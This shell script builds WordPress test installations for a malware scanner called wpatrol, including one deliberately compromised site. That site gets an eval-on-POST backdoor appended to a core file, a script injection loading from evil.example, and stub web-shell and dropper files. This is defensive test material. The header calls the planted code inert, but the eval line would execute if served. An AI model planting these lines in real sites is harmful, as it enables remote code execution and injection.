#!/bin/sh
# Builds a set of real WordPress installations to try wpatrol against:
# clean ones in every supported layout and one deliberately compromised.
#
# Usage: dev/fixtures.sh [target-dir]      (default: dev/sites)
#        ./bin/wpatrol scan --root dev/sites
#
# Only files are created: no web server or database is needed, because
# wpatrol never runs the sites it checks. The "malware" planted below is
# inert text that only looks like typical infections.
set -eu

TARGET=${1:-dev/sites}
CACHE=dev/.cache
mkdir -p "$CACHE"

download() { # url file
	if [ ! -s "$CACHE/$2" ]; then
		echo "Downloading $1"
		curl -fsSL "$1" -o "$CACHE/$2"
	fi
}

download https://wordpress.org/latest.tar.gz wordpress-en_US.tar.gz
download https://it.wordpress.org/latest-it_IT.tar.gz wordpress-it_IT.tar.gz

rm -rf "$TARGET"
mkdir -p "$TARGET"

# extract <archive> <destination>: unpacks the "wordpress" folder of a release.
extract() {
	tmp=$(mktemp -d)
	tar -xzf "$CACHE/$1" -C "$tmp"
	mkdir -p "$(dirname "$2")"
	mv "$tmp/wordpress" "$2"
	rmdir "$tmp"
}

config() { # path
	printf '<?php\n// Test fixture: not a working configuration.\n' >"$1"
}

uploads() { # content-dir
	mkdir -p "$1/uploads/2026/11"
	printf '<?php\n// Silence is golden.\n' >"$1/uploads/index.php"
	printf 'not really a jpeg' >"$1/uploads/2026/11/photo.jpg"
}

# 1. Classic, English.
extract wordpress-en_US.tar.gz "$TARGET/classic"
config "$TARGET/classic/wp-config.php"
uploads "$TARGET/classic/wp-content"

# 2. Classic, Italian package, wp-config.php one level above the web root.
extract wordpress-it_IT.tar.gz "$TARGET/classic-it/public_html"
config "$TARGET/classic-it/wp-config.php"
uploads "$TARGET/classic-it/public_html/wp-content"

# 3. RunCloud-style path.
extract wordpress-en_US.tar.gz "$TARGET/home/alice/webapps/blog"
config "$TARGET/home/alice/webapps/blog/wp-config.php"

# 4. Bedrock: core in web/wp, content in web/app.
B="$TARGET/bedrock"
extract wordpress-en_US.tar.gz "$B/web/wp"
mv "$B/web/wp/wp-content" "$B/web/app"
uploads "$B/web/app"
mkdir -p "$B/config"
printf '{"require":{"roots/wordpress":"*"}}\n' >"$B/composer.json"
printf '<?php\n' >"$B/config/application.php"
printf 'DB_NAME=bedrock\n' >"$B/.env"
config "$B/web/wp-config.php"

# 5. Radicle: public/ web root, core in public/wp, content in public/content.
R="$TARGET/radicle"
extract wordpress-en_US.tar.gz "$R/public/wp"
mv "$R/public/wp/wp-content" "$R/public/content"
mkdir -p "$R/config"
printf '{"require":{"roots/acorn":"*","roots/wordpress":"*"}}\n' >"$R/composer.json"
printf '<?php\n' >"$R/config/theme.php"
printf 'DB_NAME=radicle\n' >"$R/.env"
config "$R/public/wp-config.php"

# 6. Classic, compromised in the usual ways.
H="$TARGET/hacked"
extract wordpress-en_US.tar.gz "$H"
config "$H/wp-config.php"
uploads "$H/wp-content"
# Backdoor appended to a core file.
# shellcheck disable=SC2016 # literal PHP code
printf '\n@eval($_POST["wpatrol_fixture"]);\n' >>"$H/wp-includes/load.php"
# Script injected into a core JavaScript file.
printf '\ndocument.write("<script src=//evil.example/x.js></script>");\n' >>"$H/wp-includes/js/jquery/jquery.min.js"
# Extra PHP file hidden among core files, and a dropper in the web root.
printf '<?php // wpatrol fixture: fake backdoor\n' >"$H/wp-includes/css/class-wp-cache-helper.php"
printf '<?php // wpatrol fixture: fake dropper\n' >"$H/wp-xmlrpc-lite.php"
# A core file deleted.
rm "$H/wp-admin/about.php"
# Web shell and disguised payloads in uploads.
printf '<?php // wpatrol fixture: fake web shell\necho "inert";\n' >"$H/wp-content/uploads/2026/11/wp-update.php"
printf '<?php // wpatrol fixture: fake payload\n' >"$H/wp-content/uploads/2026/11/favicon_8f2a.ico"
printf 'jpeg' >"$H/wp-content/uploads/2026/11/image.php.jpg"

echo "Fixtures ready in $TARGET. Try: ./bin/wpatrol scan --root $TARGET"
